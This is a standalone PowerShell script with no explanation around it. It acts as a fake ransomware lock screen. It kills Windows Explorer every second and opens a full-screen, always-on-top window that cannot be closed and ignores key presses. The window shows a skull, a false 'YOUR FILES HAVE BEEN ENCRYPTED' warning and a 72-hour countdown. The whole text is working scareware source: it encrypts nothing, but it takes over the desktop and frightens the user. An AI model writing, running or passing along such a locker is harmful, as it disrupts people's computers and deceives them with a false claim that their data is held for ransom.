Add-Type -AssemblyName System.Windows.Forms,System.Drawing
Stop-Process -Name explorer -Force -ErrorAction SilentlyContinue
$kt=New-Object System.Windows.Forms.Timer
$kt.Interval=1000
$kt.Add_Tick({Stop-Process -Name explorer -Force -ErrorAction SilentlyContinue})
$kt.Start()
$f=New-Object System.Windows.Forms.Form
$f.FormBorderStyle='None';$f.WindowState='Maximized';$f.TopMost=$true;$f.ShowInTaskbar=$false
$f.BackColor='Black';$f.KeyPreview=$true;$f.Cursor=[System.Windows.Forms.Cursors]::No
$f.Add_FormClosing({$_.Cancel=$true});$f.Add_KeyDown({$_.SuppressKeyPress=$true})
$h=New-Object System.Windows.Forms.Label
$h.Dock='Top';$h.Height=100;$h.TextAlign='MiddleCenter';$h.ForeColor='Red';$h.BackColor='Black'
$h.Font=New-Object System.Drawing.Font('Consolas',32,[System.Drawing.FontStyle]::Bold)
$h.Text='    YOUR FILES HAVE BEEN ENCRYPTED    '
$art=@(
'                    uuuuuuu',
'                uu$$$$$$$$$$$uu',
'             uu$$$$$$$$$$$$$$$$$uu',
'            u$$$$$$$$$$$$$$$$$$$$$u',
'           u$$$$$$$$$$$$$$$$$$$$$$$u',
'          u$$$$$$$$$$$$$$$$$$$$$$$$$u',
'          u$$$$$$$$$$$$$$$$$$$$$$$$$u',
'          u$$$$$$"   "$$$"   "$$$$$$u',
'         "$$$$"      u$u       "$$$$"',
'           $$$u       u$u       u$$$',
'           $$$u      u$$$u      u$$$',
'            "$$$$uu$$$   $$$uu$$$$"',
'            "$$$$$$$"   "$$$$$$$"',
'               u$$$$$$$u$$$$$$$u',
'                u$"$"$"$"$"$"$u',
'     uuu        $$u$ $ $ $ $u$$       uuu',
'     u$$$$        $$$$$u$u$u$$$       u$$$$',
'     $$$$$uu      "$$$$$$$$$"     uu$$$$$$',
'  u$$$$$$$$$$$uu    """""    uuuu$$$$$$$$$$',
'   $$$$"""$$$$$$$$$$uuu   uu$$$$$$$$$"""$$$"',
'        """      ""$$$$$$$$$$$uu ""$"""',
'              uuuu ""$$$$$$$$$$uuu',
'    u$$$uuu$$$$$$$$$uu ""$$$$$$$$$$$uuu$$$',
'    $$$$$$$$$$""""           ""$$$$$$$$$$$"',
'      "$$$$$"                      ""$$$$""',
'        $$$"                         $$$$"'
)
$art=$art|%{-join($_.ToCharArray()|%{"$_$_$_"})}
$c=New-Object System.Windows.Forms.Label
$c.Dock='Fill';$c.TextAlign='MiddleCenter';$c.ForeColor='Lime';$c.BackColor='Black'
$c.Font=New-Object System.Drawing.Font('Consolas',20,[System.Drawing.FontStyle]::Bold)
$c.Text=($art|%{$_.PadRight(138)}) -join "`n"
$b=New-Object System.Windows.Forms.Label
$b.Dock='Bottom';$b.Height=60;$b.TextAlign='MiddleCenter';$b.ForeColor='Yellow';$b.BackColor='Black'
$b.Font=New-Object System.Drawing.Font('Consolas',16,[System.Drawing.FontStyle]::Bold)
$b.Text='  72:00:00  REMAINING  '
$f.Controls.Add($c);$f.Controls.Add($h);$f.Controls.Add($b)
$end=(Get-Date).AddHours(72)
$tm=New-Object System.Windows.Forms.Timer
$tm.Interval=1000
$tm.Add_Tick({$r=$end-(Get-Date);$b.Text='  '+[math]::Max(0,$r.TotalHours).ToString('00')+':'+$r.Minutes.ToString('00')+':'+$r.Seconds.ToString('00')+'  REMAINING  '})
$tm.Start()
$f.Add_Shown({
  $fs=[math]::Floor([math]::Min(($c.ClientSize.Width-40)/(138*0.7333),($c.ClientSize.Height-40)/(26*1.55))*0.92)
  if($fs -lt 6){$fs=6}
  $c.Font=New-Object System.Drawing.Font('Consolas',[float]$fs,[System.Drawing.FontStyle]::Bold)
  [System.Media.SystemSounds]::Exclamation.Play()
})
[System.Windows.Forms.Application]::Run($f)
